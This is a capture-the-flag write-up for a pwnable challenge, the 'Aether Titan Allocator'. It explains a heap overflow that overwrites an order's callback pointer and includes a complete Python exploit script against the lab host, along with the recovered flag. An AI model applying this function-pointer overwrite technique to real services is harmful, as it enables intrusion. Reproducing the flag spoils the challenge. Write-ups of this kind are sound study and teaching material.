# Aether Titan Allocator — Write-up

- **Event:** Black Hat India CTF
- **Category:** Pwnable
- **Difficulty:** Expert (1000 points)
- **Target:** Aether Titan Order Execution Gateway (`l-06cab65157b04980-8080.cb917a97.tb7.in:443`, TLS)
- **Flag:** `BlackHatIndia{titan_allocator_d1ba3ab292b3_758dcfde}`

## Challenge

The service manages limit orders in a fixed array of heap allocated chunks. Each order has a dispatch callback. The update path writes a longer payload than the order's in-bounds payload area, allowing the callback pointer to be replaced before dispatch.

## Analysis

The supplied ELF was downloaded from the challenge portal and inspected locally. It is a non-PIE x86-64 ELF. The startup banner also leaks the privileged handler address, `privileged_audit_shell = 0x4011e6`.

Each order allocation is `0x50` bytes. Its callback is stored at offset `0x48`, while the update routine starts writing at offset `0x04`. The distance from the start of the update data to the callback is therefore `0x48 - 0x04 = 0x44` (68) bytes. The update uses `read(..., 0x80)`, so it accepts enough data to overwrite the pointer.

The exploit creates an order, replaces the callback with `0x4011e6`, and dispatches the order. This enters the privileged handler, which prints the flag from the challenge service.

## Executable exploit

Requires Python 3. Run this script while the lab is active:

```sh
python3 aether_titan_allocator.py
```

Save the following as `aether_titan_allocator.py`:

```python
#!/usr/bin/env python3
import re
import socket
import ssl
import struct

HOST = "l-06cab65157b04980-8080.cb917a97.tb7.in"
PORT = 443
PRIVILEGED_AUDIT_SHELL = 0x4011E6


def recv_until(sock: ssl.SSLSocket, marker: bytes) -> bytes:
    data = bytearray()
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            raise EOFError(f"connection closed before {marker!r}; got {bytes(data)!r}")
        data.extend(chunk)
    return bytes(data)


def main() -> None:
    context = ssl.create_default_context()
    raw = socket.create_connection((HOST, PORT), timeout=8)
    with context.wrap_socket(raw, server_hostname=HOST) as sock:
        sock.settimeout(8)

        transcript = bytearray()
        transcript.extend(recv_until(sock, b"> "))

        sock.sendall(b"1\n")
        transcript.extend(recv_until(sock, b"Enter order memo (max 64 bytes): "))
        sock.sendall(b"audit\n")
        transcript.extend(recv_until(sock, b"> "))

        sock.sendall(b"3\n")
        transcript.extend(recv_until(sock, b"Enter slot index (0-7): "))
        sock.sendall(b"0\n")
        transcript.extend(recv_until(sock, b"Enter updated payload: "))

        # Update begins at chunk+4; the callback is at chunk+0x48.
        payload = b"A" * 68 + struct.pack("<Q", PRIVILEGED_AUDIT_SHELL)
        sock.sendall(payload)
        transcript.extend(recv_until(sock, b"> "))

        sock.sendall(b"4\n")
        transcript.extend(recv_until(sock, b"Enter slot index (0-7): "))
        sock.sendall(b"0\n")
        transcript.extend(recv_until(sock, b"> "))

        output = transcript.decode("latin-1", errors="replace")
        print(output, end="")
        match = re.search(r"BlackHatIndia\{[^}]+\}", output)
        if match:
            print(f"\nRecovered flag: {match.group(0)}")
        else:
            raise SystemExit("Flag was not present in the service response")


if __name__ == "__main__":
    main()
```

## Result

The dispatch operation called the overwritten function pointer and returned:

```text
[+] PRIVILEGED AUDIT DISPATCH TRIGGERED
[+] Sovereign Clearance Token: BlackHatIndia{titan_allocator_d1ba3ab292b3_758dcfde}
```
